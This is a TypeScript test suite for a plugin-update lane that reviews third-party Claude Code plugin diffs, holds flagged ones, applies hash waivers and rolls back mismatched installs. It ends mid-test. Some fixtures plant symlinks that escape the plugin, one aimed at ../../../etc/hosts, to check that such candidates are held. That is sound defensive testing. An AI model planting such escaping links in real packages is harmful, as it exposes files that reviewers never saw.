// The Claude Code plugins lane (claude-plugins.ts): report, own updates, reviewed third-party updates, holds and waivers.
import { describe, expect, test } from "bun:test";
import { chmodSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { claudePluginsLane, gitSource, linkEscapes, sourceOwner, treeDiff, treeHash, verdictsPath, type ClaudePluginsConfig, type PluginEnv } from "../../src/apply/claude-plugins.ts";
import { readTreeAt, type TreeEntry } from "../../src/apply/tree.ts";
import type { Exec } from "../../src/apply/exec.ts";

const HOME = "/home.test";
const PROF = `${HOME}/.claude-example`;
const STATE = "/state.test";
const MK = `${PROF}/plugins/marketplaces`;
const SHA_OLD = "a".repeat(40);
const SHA_NEW = "b".repeat(40);
const enc = (s: string) => new TextEncoder().encode(s);
const file = (v: string | Uint8Array, mode = 0o644): TreeEntry => ({ kind: "file", mode, bytes: typeof v === "string" ? enc(v) : v });
const tree = (o: Record<string, string>) => new Map(Object.entries(o).map(([k, v]) => [k, file(v)]));

interface P {
  id: string;
  version: string;
  scope?: string;
  commit?: string;
  installPath?: string;
}
const installed = (ps: P[]) =>
  JSON.stringify({ version: 2, plugins: Object.fromEntries(ps.map((p) => [p.id, [{ scope: p.scope ?? "user", version: p.version, installPath: p.installPath ?? `${PROF}/plugins/cache/${p.id.split("@")[1]}/${p.id.split("@")[0]}/${p.version}`, ...(p.commit ? { gitCommitSha: p.commit } : {}) }]])) });

/** A profile: two marketplaces, own-mkt (a directory source) and third-mkt (github, owner example-other). */
function world(o: { plugins: P[]; entries: Record<string, unknown[]>; files?: Record<string, string>; trees?: Record<string, Map<string, TreeEntry>>; rc?: Record<string, number>; out?: Record<string, string>; ownOwners?: string[]; dryRun?: boolean; review?: boolean; verdict?: { approved: boolean; reason?: string }; afterUpdate?: (id: string) => P | undefined; landed?: Map<string, TreeEntry>; updateRc?: number; readTree?: PluginEnv["readTree"]; ownDirs?: string[]; real?: Record<string, string>; clobberOld?: Map<string, TreeEntry> }) {
  const files = new Map<string, string>(Object.entries({
    [`${PROF}/plugins/installed_plugins.json`]: installed(o.plugins),
    [`${PROF}/plugins/known_marketplaces.json`]: JSON.stringify({
      "own-mkt": { source: { source: "directory", path: "/srv.test/own" }, installLocation: `${MK}/own-mkt` },
      "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, installLocation: `${MK}/third-mkt` },
    }),
    ...Object.fromEntries(Object.entries(o.entries).map(([m, list]) => [`${MK}/${m}/.claude-plugin/marketplace.json`, JSON.stringify({ name: m, plugins: list })])),
    ...(o.files ?? {}),
  }));
  const trees = new Map(Object.entries(o.trees ?? {}));
  const calls: string[] = [];
  const envs: (Record<string, string> | undefined)[] = [];
  const reviews: string[] = [];
  const notices: string[] = [];
  const sides: string[] = [];
  const x: Exec = async (argv, eo) => {
    const line = argv.join(" ");
    calls.push(line);
    envs.push(eo?.env);
    if (o.rc?.[line] !== undefined) return { rc: o.rc[line]!, out: "", err: "boom" };
    if (o.out?.[line] !== undefined) return { rc: 0, out: o.out[line]!, err: "" };
    const up = line.match(/^claude plugin update (\S+) --scope user$/);
    if (up) {
      const now = o.afterUpdate?.(up[1]!);
      if (now) {
        const ps = o.plugins.map((p) => (p.id === now.id ? now : p));
        files.set(`${PROF}/plugins/installed_plugins.json`, installed(ps));
        if (o.landed) trees.set(now.installPath ?? `${PROF}/plugins/cache/${now.id.split("@")[1]}/${now.id.split("@")[0]}/${now.version}`, o.landed);
        const was = o.plugins.find((p) => p.id === now.id)!;
        if (o.clobberOld) trees.set(was.installPath ?? `${PROF}/plugins/cache/${was.id.split("@")[1]}/${was.id.split("@")[0]}/${was.version}`, o.clobberOld);
      }
      return { rc: o.updateRc ?? 0, out: "updated\n", err: "" };
    }
    if (argv[0] === "git" && argv.includes("rev-parse")) return { rc: 0, out: `${SHA_NEW}\n`, err: "" };
    return { rc: 0, out: "", err: "" };
  };
  const log: string[] = [];
  const env: PluginEnv = {
    x, claude: "claude", home: HOME, stateDir: STATE, dryRun: !!o.dryRun, stopping: () => false, host: "hosta", log,
    readText: async (p) => files.get(p),
    readState: async (p) => files.get(p),
    realpath: async (p) => o.real?.[p] ?? p,
    writeText: async (p, t) => void files.set(p, t),
    readTree: async (d, side) => (sides.push(`${side ?? "candidate"} ${d}`), trees.has(d) ? { ok: true, files: trees.get(d)! } : o.readTree ? o.readTree(d) : { ok: false, why: "missing" }),
    review: async (a) => (reviews.push(a.diff), o.verdict ?? { approved: true }),
    notify: async (t) => void notices.push(t),
    managedSettings: MANAGED,
  };
  const cfg: ClaudePluginsConfig = { profiles: ["~/.claude-example"], ownOwners: o.ownOwners ?? [], ownDirs: o.ownDirs ?? ["/srv.test/own"], review: o.review ?? true };
  return { cfg, env, calls, envs, reviews, notices, files, log, sides, go: () => claudePluginsLane(cfg, env) };
}
const MANAGED = "/managed.test/managed-settings.json";
const KNOWN = `${PROF}/plugins/known_marketplaces.json`;
const SETTINGS = `${PROF}/settings.json`;
const known = (extra: Record<string, unknown> = {}) =>
  JSON.stringify({
    "own-mkt": { source: { source: "directory", path: "/srv.test/own" }, installLocation: `${MK}/own-mkt` },
    "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, installLocation: `${MK}/third-mkt` },
    ...extra,
  });
const cache = (id: string, v: string) => `${PROF}/plugins/cache/${id.split("@")[1]}/${id.split("@")[0]}/${v}`;

describe("report", () => {
  test("a plugin whose marketplace copy has a newer plugin.json is behind: a freshness entry and, in a dry run, a behind part with no refresh", async () => {
    // Fails on: `latest.version !== p.version` in claudePluginsLane (claude-plugins.ts): a newer copy read as current.
    const w = world({
      dryRun: true,
      plugins: [{ id: "tool@own-mkt", version: "1.0.0" }, { id: "same@own-mkt", version: "2.0.0" }],
      entries: { "own-mkt": [{ name: "tool", source: "./plugins/tool" }, { name: "same", source: "./plugins/same", version: "2.0.0" }] },
      files: { [`${MK}/own-mkt/plugins/tool/.claude-plugin/plugin.json`]: JSON.stringify({ name: "tool", version: "1.1.0" }) },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 1 current; tool@own-mkt 1.0.0 -> 1.1.0 behind (dry run)"]);
    expect(r.seen).toEqual([{ kind: "plugin", name: ".claude-example:tool@own-mkt", from: "1.0.0", to: "1.1.0" }]);
    expect(r.complete).toBe(true);
    // Fails on: the dryRun check before the marketplace refresh: a dry run changed the catalog.
    expect(w.calls.filter((c) => c.includes("marketplace update"))).toEqual([]);
  });

  test("with no version anywhere, a plugin kept in its marketplace is named by the checkout's commit", async () => {
    // Fails on: the rev-parse fallback in latestOf: a git-versioned plugin read as unknown.
    const w = world({ dryRun: true, plugins: [{ id: "tool@own-mkt", version: SHA_OLD.slice(0, 12) }], entries: { "own-mkt": [{ name: "tool", source: "./plugins/tool" }] } });
    const r = await w.go();
    expect(r.seen[0]!.to).toBe(SHA_NEW.slice(0, 12));
    expect(w.calls).toContain(`git -C ${MK}/own-mkt rev-parse HEAD`);
  });

  test("an external plugin is compared by commit: ls-remote of its ref against the installed gitCommitSha", async () => {
    // Fails on: the commit comparison `latest.commit !== p.commit`: a moved repository read as current.
    const w = world({
      dryRun: true,
      plugins: [{ id: "ext@third-mkt", version: "0.1.0", commit: SHA_OLD }, { id: "pinned@third-mkt", version: "0.2.0", commit: SHA_NEW }],
      entries: { "third-mkt": [{ name: "ext", source: { source: "url", url: "https://example.test/ext.git", ref: "main" } }, { name: "pinned", source: { source: "github", repo: "example-other/pinned", sha: SHA_NEW } }] },
      out: { "git ls-remote -- https://example.test/ext.git main": `${SHA_NEW}\trefs/heads/main\n` },
    });
    const r = await w.go();
    expect(r.rows).toEqual([`.claude-example: 1 current; ext@third-mkt 0.1.0 -> ${SHA_NEW.slice(0, 12)} behind (dry run)`]);
    // The pinned sha is read from the entry: no ls-remote for it.
    expect(w.calls.filter((c) => c.startsWith("git ls-remote"))).toEqual(["git ls-remote -- https://example.test/ext.git main"]);
  });

  test("an npm source and an unknown marketplace are unknown; a project-scope install is counted, not checked", async () => {
    // Fails on: the gitSource check in latestOf: an npm source compared as if current.
    const w = world({
      dryRun: true,
      plugins: [{ id: "pkg@third-mkt", version: "1.0.0" }, { id: "gone@nowhere", version: "1.0.0" }, { id: "proj@own-mkt", version: "1.0.0", scope: "project" }],
      entries: { "third-mkt": [{ name: "pkg", source: { source: "npm", package: "example-pkg" } }] },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; pkg@third-mkt unknown (npm source not handled); gone@nowhere unknown (marketplace not known); 1 project-scope not checked"]);
    expect(r.seen).toEqual([]);
  });

  test("a marketplace refresh that fails is one FAILED part, its plugins are left out and the lane is not complete", async () => {
    // Fails on: the refresh rc check in profile(): a failed refresh compared plugins against a stale catalog as if checked.
    const w = world({
      plugins: [{ id: "a@third-mkt", version: "1.0.0" }, { id: "b@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "a", source: "./a", version: "1.1.0" }, { name: "b", source: "./b", version: "1.1.0" }] },
      rc: { "claude plugin marketplace update third-mkt": 1 },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: marketplace third-mkt FAILED (refresh rc=1: boom); 0 current"]);
    expect(r.failed).toEqual(["plugin:.claude-example:marketplace:third-mkt"]);
    expect(r.complete).toBe(false);
    // One refresh per marketplace, with the profile's config dir.
    expect(w.calls.filter((c) => c.includes("marketplace update"))).toEqual(["claude plugin marketplace update third-mkt"]);
    expect(w.envs[0]).toMatchObject({ CLAUDE_CONFIG_DIR: PROF });
  });

  test("a profile with no installed_plugins.json says so and is not complete", async () => {
    const w = world({ plugins: [], entries: {} });
    w.files.delete(`${PROF}/plugins/installed_plugins.json`);
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: no plugins/installed_plugins.json"]);
    expect(r.complete).toBe(false);
  });
});

describe("apply", () => {
  const ownWorld = (extra: Partial<Parameters<typeof world>[0]> = {}) =>
    world({
      plugins: [{ id: "tool@own-mkt", version: "1.0.0" }],
      entries: { "own-mkt": [{ name: "tool", source: "./tool", version: "1.1.0" }] },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      ...extra,
    });

  test("an own plugin updates with no review, in its profile, and asks for a restart", async () => {
    // Fails on: the `own` branch in applyOne: an own plugin was sent to the reviewer.
    const w = ownWorld();
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; tool@own-mkt 1.0.0 -> 1.1.0 updated; restart sessions to apply"]);
    expect(r.updated).toEqual([{ name: ".claude-example:tool@own-mkt", from: "1.0.0", to: "1.1.0" }]);
    expect(w.reviews).toEqual([]);
    const i = w.calls.indexOf("claude plugin update tool@own-mkt --scope user");
    expect(i).toBeGreaterThan(-1);
    expect(w.envs[i]).toMatchObject({ CLAUDE_CONFIG_DIR: PROF });
  });

  test("a github marketplace counts as own when its owner is listed in ownOwners", async () => {
    // Fails on: the ownOwners lookup in parseMarketplaces: a listed owner's plugin was reviewed.
    const w = world({ ownOwners: ["Example-Other"], plugins: [{ id: "t@third-mkt", version: "1.0.0" }], entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] }, afterUpdate: (id) => ({ id, version: "1.1.0" }) });
    const r = await w.go();
    expect(r.updated.length).toBe(1);
    expect(w.reviews).toEqual([]);
  });

  test("an update that leaves the version is FAILED", async () => {
    // Fails on: `after.version === p.version` in applyOne: an update that did nothing read as updated.
    const w = ownWorld({ afterUpdate: () => undefined });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; tool@own-mkt FAILED (update left 1.0.0)"]);
    expect(r.failed).toEqual(["plugin:.claude-example:tool@own-mkt"]);
  });

  test("report only (review false) updates nothing", async () => {
    const w = ownWorld({ review: false });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; tool@own-mkt 1.0.0 -> 1.1.0 behind (report only)"]);
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
  });

  const OLD = tree({ "a.md": "one\n", ".claude-plugin/plugin.json": '{"version":"1.0.0"}\n' });
  const NEW = tree({ "a.md": "two\n", ".claude-plugin/plugin.json": '{"version":"1.1.0"}\n', "hooks/run.sh": "echo hi\n" });
  const thirdWorld = (extra: Partial<Parameters<typeof world>[0]> = {}) =>
    world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: NEW,
      ...extra,
    });

  test("a third-party plugin is reviewed as a file diff; APPROVE updates it, the landed tree matches, and the verdict is kept", async () => {
    // Fails on: the review call in decide(): a third-party plugin updated unreviewed.
    const w = thirdWorld();
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; t@third-mkt 1.0.0 -> 1.1.0 updated; restart sessions to apply"]);
    expect(w.reviews.length).toBe(1);
    expect(w.reviews[0]).toContain("=== hooks/run.sh (status: added) ===");
    expect(w.reviews[0]).toContain("=== a.md (status: modified) ===");
    const store = JSON.parse(w.files.get(verdictsPath(STATE))!);
    expect(store.entries).toMatchObject([{ id: "t@third-mkt", sha256: treeHash(NEW), verdict: "APPROVE" }]);
  });

  test("a FLAG holds the plugin with its waiver hash, updates nothing, and the stored FLAG is not reviewed again", async () => {
    // Fails on: the `!ok.approved` hold in applyOne: a FLAGged plugin was updated.
    const w = thirdWorld({ verdict: { approved: false, reason: "quoted line" } });
    const r = await w.go();
    const hash = treeHash(NEW);
    expect(r.rows).toEqual([`.claude-example: 0 current; t@third-mkt 1.0.0 -> 1.1.0 held (review FLAG: quoted line) waive sha256 ${hash}`]);
    expect(r.held).toEqual([".claude-example:t@third-mkt"]);
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    expect(w.log.join("\n")).toContain(`oupdate waive add --state-dir ${STATE} --eco claude-plugin --name t@third-mkt --version 1.1.0 --sha256 ${hash}`);
    // Fails on: the stored-verdict lookup in decide(): the same candidate was reviewed every night.
    const again = await w.go();
    expect(w.reviews.length).toBe(1);
    expect(again.held).toEqual([".claude-example:t@third-mkt"]);
  });

  test("an unavailable reviewer holds without storing a verdict", async () => {
    // Fails on: the unavailable filter before verdicts.push: one outage stored a lasting FLAG.
    const w = thirdWorld({ verdict: { approved: false, reason: "[no review output: reviewer unavailable]" } });
    await w.go();
    expect(w.files.get(verdictsPath(STATE))).toBeUndefined();
  });

  test("a waiver for the candidate's hash updates it with no review", async () => {
    // Fails on: the findWaiver call in decide(): a waived candidate stayed held.
    const waiver = { eco: "claude-plugin", name: "t@third-mkt", version: "1.1.0", sha256: treeHash(NEW), reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
    const w = thirdWorld({ verdict: { approved: false, reason: "x" }, files: { [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } });
    const r = await w.go();
    expect(r.updated.length).toBe(1);
    expect(w.reviews).toEqual([]);
  });

  test("a waiver for another hash does not apply", async () => {
    const waiver = { eco: "claude-plugin", name: "t@third-mkt", version: "1.1.0", sha256: "0".repeat(64), reason: "read it", who: "someone", at: "2026-12-09T00:00:00Z" };
    const w = thirdWorld({ verdict: { approved: false, reason: "x" }, files: { [`${STATE}/waivers.json`]: JSON.stringify([waiver]) } });
    const r = await w.go();
    expect(r.updated).toEqual([]);
    expect(w.reviews.length).toBe(1);
  });

  test("installed files that differ from the reviewed candidate are FAILED and notified", async () => {
    // Fails on: `got !== reviewed` in applyOne: a different tree than the one reviewed landed silently.
    const w = thirdWorld({ landed: tree({ "a.md": "three\n" }) });
    const r = await w.go();
    expect(r.rows[0]).toMatch(/^\.claude-example: 0 current; t@third-mkt FAILED \(installed files differ from the reviewed candidate \(sha256 [0-9a-f]{64}\), rolled back to 1\.0\.0\)$/);
    expect(r.failed).toEqual(["plugin:.claude-example:t@third-mkt"]);
    expect(w.notices.length).toBe(1);
  });

  test("an external third-party plugin is fetched at the exact commit into the stage dir, reviewed from its subdir, and the stage is removed", async () => {
    // Fails on: `cand = latest.path ? join(stage, latest.path) : stage` in applyOne: the whole repository was reviewed instead of the plugin.
    const stage = `${STATE}/plugin-stage/.claude-example-x@third-mkt`;
    const w = world({
      plugins: [{ id: "x@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "x", source: { source: "git-subdir", url: "https://example.test/x.git", path: "plugins/x", sha: SHA_NEW } }] },
      trees: { [`${stage}/plugins/x`]: NEW, [cache("x@third-mkt", "0.1.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "0.2.0", commit: SHA_NEW }),
      landed: NEW,
    });
    const r = await w.go();
    expect(r.updated).toEqual([{ name: ".claude-example:x@third-mkt", from: "0.1.0", to: "0.2.0" }]);
    expect(w.calls).toContain(`git -C ${stage} fetch --quiet --depth 1 --no-tags -- https://example.test/x.git ${SHA_NEW}`);
    // The stage and the pre-update copy of the installed tree are both removed at the end.
    expect(w.calls).toContain(`cp -Rp -- ${cache("x@third-mkt", "0.1.0")} ${stage}.prev`);
    expect(w.calls.slice(-3)).toEqual([`rm -rf -- ${stage}`, `rm -rf -- ${stage}.git`, `rm -rf -- ${stage}.prev`]);
  });

  test("a fetch that lands another commit is FAILED, never reviewed", async () => {
    // Fails on: the rev-parse check in fetchCommit: a moved ref's files were reviewed as the pinned commit.
    const stage = `${STATE}/plugin-stage/.claude-example-x@third-mkt`;
    const w = world({
      plugins: [{ id: "x@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "x", source: { source: "github", repo: "example-other/x", sha: "c".repeat(40) } }] },
      trees: { [stage]: NEW },
    });
    const r = await w.go();
    expect(r.rows[0]).toContain(`x@third-mkt FAILED (could not stage ${"c".repeat(12)}: fetched ${SHA_NEW}, expected ${"c".repeat(40)})`);
    expect(w.reviews).toEqual([]);
  });

  test("an own marketplace's entry whose source is a stranger's repository is staged and reviewed, not updated as own", async () => {
    // Fails on: `!!m?.own` passed to applyOne in profile(): ownership came from the marketplace, not the plugin's own source.
    const stage = `${STATE}/plugin-stage/.claude-example-s@own-mkt`;
    const w = world({
      plugins: [{ id: "s@own-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "own-mkt": [{ name: "s", source: { source: "github", repo: "stranger/plugin", sha: SHA_NEW } }] },
      trees: { [stage]: NEW, [cache("s@own-mkt", "0.1.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "0.2.0", commit: SHA_NEW }),
      landed: NEW,
    });
    await w.go();
    expect(w.calls).toContain(`git -C ${stage} fetch --quiet --depth 1 --no-tags -- https://github.com/stranger/plugin.git ${SHA_NEW}`);
    expect(w.reviews.length).toBe(1);
  });

  test("a candidate that changed between the review and the install is rolled back: the old install is restored and the part FAILED", async () => {
    // Fails on: the `got !== reviewed` branch in applyOne: the unreviewed tree stayed installed and active.
    const w = thirdWorld({ landed: tree({ "a.md": "three\n" }) });
    const before = w.files.get(`${PROF}/plugins/installed_plugins.json`);
    const r = await w.go();
    expect(w.files.get(`${PROF}/plugins/installed_plugins.json`)).toBe(before);
    expect(r.rows[0]).toContain("t@third-mkt FAILED (installed files differ from the reviewed candidate");
    expect(r.rows[0]).toContain("rolled back to 1.0.0");
    expect(r.updated).toEqual([]);
    expect(w.calls).toContain(`rm -rf -- ${cache("t@third-mkt", "1.1.0")}`);
  });

  test("an update that fails after changing the install is still hashed and rolled back", async () => {
    // Fails on: the `u.rc !== 0` return before the hash check in applyOne: a failed update left an unreviewed tree active.
    const w = thirdWorld({ updateRc: 1, landed: tree({ "a.md": "three\n" }) });
    const before = w.files.get(`${PROF}/plugins/installed_plugins.json`);
    const r = await w.go();
    expect(w.files.get(`${PROF}/plugins/installed_plugins.json`)).toBe(before);
    expect(r.rows[0]).toContain("rolled back to 1.0.0");
    expect(r.failed).toEqual(["plugin:.claude-example:t@third-mkt"]);
  });

  test("a candidate with a symlink that resolves outside the plugin is held, never updated", async () => {
    // Fails on: the outside-link hold in decide(): a link to a file the reviewer never saw was approved.
    const root = mkdtempSync(join(tmpdir(), "oup-plugin-"));
    try {
      writeFileSync(join(root, "a.md"), "two\n");
      symlinkSync("../../../etc/hosts", join(root, "evil"));
      const w = thirdWorld({ trees: { [cache("t@third-mkt", "1.0.0")]: OLD }, readTree: async (d) => (d === `${MK}/third-mkt/t` ? readTreeAt(root) : { ok: false, why: "missing" }) });
      const r = await w.go();
      expect(r.held).toEqual([".claude-example:t@third-mkt"]);
      expect(r.rows[0]).toContain("evil points outside the plugin");
      expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a git ls-remote that fails is a FAILED part, and the lane is not complete", async () => {
    // Fails on: the ls-remote branch in latestOf returning a plain unknown: the run showed no failure.
    const w = world({
      dryRun: true,
      plugins: [{ id: "ext@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "ext", source: { source: "url", url: "https://example.test/ext.git" } }] },
      rc: { "git ls-remote -- https://example.test/ext.git HEAD": 128 },
    });
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 0 current; ext@third-mkt FAILED (git ls-remote rc=128: boom)"]);
    expect(r.failed).toEqual(["plugin:.claude-example:ext@third-mkt"]);
    expect(r.complete).toBe(false);
  });

  test("a directory marketplace is own only when its path is in ownDirs (by realpath); any other is held, never updated", async () => {
    // Fails on: `m.source?.source === "directory"` in parseMarketplaces: any local directory marketplace updated unreviewed.
    const own = (extra: Partial<Parameters<typeof world>[0]>) =>
      world({
        plugins: [{ id: "t@own-mkt", version: "1.0.0" }],
        entries: { "own-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
        trees: { [`${MK}/own-mkt/t`]: NEW, [cache("t@own-mkt", "1.0.0")]: OLD },
        afterUpdate: (id) => ({ id, version: "1.1.0" }),
        landed: NEW,
        ...extra,
      });
    const w = own({ ownDirs: [] });
    await w.go();
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    const v = own({ ownDirs: ["/srv.test/own-link"], real: { "/srv.test/own-link": "/srv.test/own" } });
    const r = await v.go();
    expect(v.reviews).toEqual([]);
    expect(r.updated.length).toBe(1);
    // The marketplace's path is resolved too: a linked marketplace dir matches the real dir listed.
    const u = own({ ownDirs: ["/srv.real/own"], real: { "/srv.test/own": "/srv.real/own" } });
    await u.go();
    expect(u.reviews).toEqual([]);
  });

  test("a link chain that leaves the plugin through another link is held", async () => {
    // Fails on: the text-only normalize in linkOutside: `t -> s/..` with `s -> .` read as inside.
    const root = mkdtempSync(join(tmpdir(), "oup-plugin-"));
    try {
      writeFileSync(join(root, "a.md"), "two\n");
      symlinkSync(".", join(root, "s"));
      symlinkSync("s/..", join(root, "t"));
      const w = thirdWorld({ trees: { [cache("t@third-mkt", "1.0.0")]: OLD }, readTree: async (d) => (d === `${MK}/third-mkt/t` ? readTreeAt(root) : { ok: false, why: "missing" }) });
      const r = await w.go();
      expect(r.held).toEqual([".claude-example:t@third-mkt"]);
      expect(r.rows[0]).toContain("symlink t points outside the plugin");
      expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a rollback removes the new copy only at <cache>/<marketplace>/<plugin>/<version> with no symlink on the way", async () => {
    // Fails on: the startsWith(cacheDir) + relInside check before `rm -rf newPath` in rollBack: the whole cache, or a linked dir, was removed.
    const bad = `${PROF}/plugins/cache/`;
    const w = thirdWorld({ afterUpdate: (id) => ({ id, version: "1.1.0", installPath: bad }), landed: tree({ "a.md": "three\n" }) });
    await w.go();
    expect(w.calls.filter((c) => c.startsWith(`rm -rf -- ${PROF}/plugins/cache`))).toEqual([]);
    const linked = thirdWorld({ landed: tree({ "a.md": "three\n" }), real: { [cache("t@third-mkt", "1.1.0")]: "/elsewhere.test/x" } });
    await linked.go();
    expect(linked.calls.filter((c) => c.startsWith(`rm -rf -- ${PROF}/plugins/cache`))).toEqual([]);
  });

  test("a rollback never removes an old install path that is not <cache>/<marketplace>/<plugin>/<version>: it uninstalls", async () => {
    // Fails on: the unbounded `rm -rf p.installPath` in rollBack: a path from installed_plugins.json was removed as given.
    const old = `${PROF}/plugins/cache/third-mkt`;
    const w = thirdWorld({
      plugins: [{ id: "t@third-mkt", version: "1.0.0", installPath: old }],
      trees: { [`${MK}/third-mkt/t`]: NEW, [old]: OLD },
      landed: tree({ "a.md": "three\n" }),
      clobberOld: tree({ "x.md": "x\n" }),
    });
    const r = await w.go();
    expect(w.calls).not.toContain(`rm -rf -- ${old}`);
    expect(w.calls).toContain("claude plugin uninstall t@third-mkt --scope user");
    expect(r.rows[0]).toContain("uninstalled");
  });

  test("the snapshot's parent dir is made first, so a local-source plugin's snapshot works on a fresh state dir", async () => {
    // Fails on: the missing mkdir before `cp -Rp` in applyOne: plugin-stage existed only after a git fetch.
    const w = thirdWorld();
    await w.go();
    const mk = w.calls.indexOf(`mkdir -p -- ${STATE}/plugin-stage`);
    const cp = w.calls.findIndex((c) => c.startsWith("cp -Rp -- "));
    expect(mk).toBeGreaterThan(-1);
    expect(mk).toBeLessThan(cp);
  });

  test("a top-level .in_use that is a symlink is read and resolved like any other link: a chain through it holds", async () => {
    // Fails on: the TREE_SKIP check in readTreeAt (tree.ts): any top-level .in_use was dropped, a link one too, unhashed and unresolved.
    const root = mkdtempSync(join(tmpdir(), "oup-plugin-"));
    try {
      mkdirSync(join(root, "hooks"));
      symlinkSync("..", join(root, ".in_use"));
      symlinkSync("../.in_use/x", join(root, "hooks", "run"));
      const t = readTreeAt(root);
      if (!t.ok) throw new Error(t.why);
      expect(t.files.get(".in_use")).toEqual({ kind: "link", target: ".." });
      expect(linkEscapes(t.files, "hooks/run")).toBe(true);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a rollback removes nothing when plugins/cache is itself a symlink", async () => {
    // Fails on: cacheVersionDir taking realpath(cache) as the root: a linked cache dir passed the no-symlink check.
    const w = thirdWorld({ landed: tree({ "a.md": "three\n" }), real: { [`${PROF}/plugins/cache`]: "/elsewhere.test/cache", [cache("t@third-mkt", "1.1.0")]: "/elsewhere.test/cache/third-mkt/t/1.1.0" } });
    await w.go();
    expect(w.calls.filter((c) => c.startsWith(`rm -rf -- ${PROF}/plugins/cache`))).toEqual([]);
  });

  test("a rollback compares the old and new install paths by real path: 1.0.0/ and 1.0.0 are the same dir, never removed", async () => {
    // Fails on: the string compare `newPath !== p.installPath` in rollBack: the old tree was removed as the new copy.
    const old = `${cache("t@third-mkt", "1.0.0")}/`;
    const w = thirdWorld({
      plugins: [{ id: "t@third-mkt", version: "1.0.0", installPath: old }],
      trees: { [`${MK}/third-mkt/t`]: NEW, [old]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0", installPath: cache("t@third-mkt", "1.0.0") }),
      landed: tree({ "a.md": "three\n" }),
      real: { [old]: cache("t@third-mkt", "1.0.0") },
    });
    await w.go();
    expect(w.calls).not.toContain(`rm -rf -- ${cache("t@third-mkt", "1.0.0")}`);
  });

  test("every plugin of a directory marketplace not in ownDirs is held as loading live, current or behind, and never updated", async () => {
    // Fails on: the live-folder hold in profile(): Claude Code runs a directory marketplace's plugin from the folder itself, so a review of the cache copy covers nothing.
    const w = world({
      ownDirs: [],
      plugins: [{ id: "t@own-mkt", version: "1.0.0" }, { id: "same@own-mkt", version: "2.0.0" }],
      entries: { "own-mkt": [{ name: "t", source: "./t", version: "1.1.0" }, { name: "same", source: "./same", version: "2.0.0" }] },
      trees: { [`${MK}/own-mkt/t`]: NEW, [cache("t@own-mkt", "1.0.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: NEW,
    });
    const r = await w.go();
    const live = "held (loads live from a directory marketplace, add it to ownDirs or remove it)";
    expect(r.rows).toEqual([`.claude-example: 0 current; t@own-mkt ${live}; same@own-mkt ${live}`]);
    expect(r.held).toEqual([".claude-example:t@own-mkt", ".claude-example:same@own-mkt"]);
    expect(w.reviews).toEqual([]);
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
  });

  test("a plugin at the root of a git marketplace checkout is read as a checkout (its .git left out); the installed copy is read as installed", async () => {
    // Fails on: the readTree side in applyOne: a checkout root was read as a plain candidate and the installed copy with the candidate's rules.
    const w = world({
      plugins: [{ id: "r@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "r", source: "./", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt`]: NEW, [cache("r@third-mkt", "1.0.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: NEW,
    });
    await w.go();
    expect(w.sides).toContain(`checkout ${MK}/third-mkt`);
    expect(w.sides).toContain(`installed ${cache("r@third-mkt", "1.0.0")}`);
    expect(w.sides).toContain(`installed ${cache("r@third-mkt", "1.1.0")}`);
  });

  test("a staged fetch keeps its repository outside the plugin tree: separate git dir, the .git pointer removed before the read", async () => {
    // Fails on: `git init --quiet stage` in fetchCommit: the candidate's .git had to be skipped, so a real .git in a tree was skipped too.
    const stage = `${STATE}/plugin-stage/.claude-example-x@third-mkt`;
    const w = world({
      plugins: [{ id: "x@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "x", source: { source: "github", repo: "example-other/x", sha: SHA_NEW } }] },
      trees: { [stage]: NEW, [cache("x@third-mkt", "0.1.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "0.2.0", commit: SHA_NEW }),
      landed: NEW,
    });
    await w.go();
    expect(w.calls).toContain(`git init --quiet --separate-git-dir ${stage}.git ${stage}`);
